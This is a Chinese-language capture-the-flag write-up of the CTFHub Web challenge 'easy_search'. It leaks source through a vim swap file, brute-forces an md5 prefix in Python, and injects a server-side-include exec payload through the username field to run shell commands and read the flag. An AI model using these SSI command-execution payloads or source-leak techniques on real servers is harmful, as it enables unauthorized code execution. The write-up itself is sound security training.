---
layout: null
---

### 题目名称：easy_search

题目来源：CTFHub（原题：2020-BDJCTF-Web-easy_search）

题目类别：Web

题目描述：

![登录页](Ch-ph-wp34-1.jpg)

页面就是一个登录框，两个输入框 username 和 password，POST 到 index.php，页脚写着 bjd.cn。

### 解题思路

先试普通登录、单引号注入，全是 Failed，没有回显差异，说明不是常规注入。改成传数组：username[]=1&password[]=1，页面直接报 PHP Warning，说 md5() expects parameter 1 to be string，并且给出了文件路径和行号 /var/www/html/index.php on line 27——说明密码是过 md5 的，而且错误没关。

既然知道是 PHP，就顺手扫一下源码备份，扫到 /index.php.swp 能直接下载，是 vim 没正常退出留下的交换文件，里面就是完整源码。

源码里最关键的三行：$admin = '6d0bc1'，判断条件是 substr(md5($_POST['password']),0,6) 等于它；登录成功后会把 $_POST['username'] 原样写进 public/ 下一个随机命名的 .shtml 文件里。所以要做两件事：一是爆破一个 md5 前六位是 6d0bc1 的密码，二是把 SSI 指令当用户名传进去。

爆破很快，纯数字试到 2020666 就命中了。登录成功后响应头里有个 Url_Is_Here，直接给了生成的 .shtml 路径，不用猜文件名。把用户名换成 SSI 的 exec 指令，再访问那个 .shtml，命令就执行了。

### 详细步骤

1. 试普通登录和注入，都没反应

    ```
    admin/admin        →  alert('[!] Failed')
    admin' or 1=1#     →  alert('[!] Failed')
    ```

2. 传数组，让 PHP 报错泄露行号

    ```
    username[]=1&password[]=1
    ```

    返回：

    ```
    Warning: md5() expects parameter 1 to be string, array given
    in /var/www/html/index.php on line 27
    ```

3. 扫源码备份，发现 vim 交换文件

    ```
    /index.php.swp   →  HTTP 200，1117 字节
    ```

    下载后能直接看出源码

4. 源码关键部分

    ```php
    if(isset($_POST['username']) and $_POST['username'] != '' )
    {
        $admin = '6d0bc1';
        if ( $admin == substr(md5($_POST['password']),0,6)) {
            echo "<script>alert('[+] Welcome to manage system')</script>";
            $file_shtml = "public/".get_hash().".shtml";
            $shtml = fopen($file_shtml, "w") or die("Unable to open file!");
            $text = '
            <h1>Hello,'.$_POST['username'].'</h1>
            ';
            fwrite($shtml,$text);
            fclose($shtml);
            echo "[!] Header  error ...";
        } else {
            echo "<script>alert('[!] Failed')</script>";
        }
    }
    ```

    两个点：密码的 md5 前六位要等于 6d0bc1；username 原样写进 .shtml

5. 爆破密码

    ```python
    import hashlib
    for i in range(60000000):
        s = str(i)
        if hashlib.md5(s.encode()).hexdigest().startswith("6d0bc1"):
            print(s); break
    ```

    命中：

    ```
    2020666  →  md5 = 6d0bc1153791aa2b4e18b4f344f26ab4
    ```

6. 用这个密码登录，响应头给出生成的文件路径

    ```
    Url_Is_Here: public/09e03ec9cdf9361a07c0dcf39f87765fe581bf7d.shtml
    ```

7. 用 SSI 当用户名，执行命令

    ```
    username=<!--#exec cmd="ls /"-->
    password=2020666
    ```

    访问生成的 .shtml，页面里的 Hello 后面就是命令输出

8. 先看根目录，没有 flag；再看站点目录

    ```
    <!--#exec cmd="ls -la /var/www/html"-->
    ```

    发现 flag_990c66bf85a09c664f0b6741840499b2

9. 读这个文件

    ```
    <!--#exec cmd="cat /var/www/html/flag_990c66bf85a09c664f0b6741840499b2"-->
    ```

    页面返回 ctfhub{9727cd7a8c6198b7c846efad}，获得flag

### Payload

```
username=<!--#exec cmd="cat /var/www/html/flag_990c66bf85a09c664f0b6741840499b2"-->
password=2020666
```

（登录后从响应头 Url_Is_Here 拿到 .shtml 路径，再访问它）

### flag

ctfhub{9727cd7a8c6198b7c846efad}

### 总结&反思
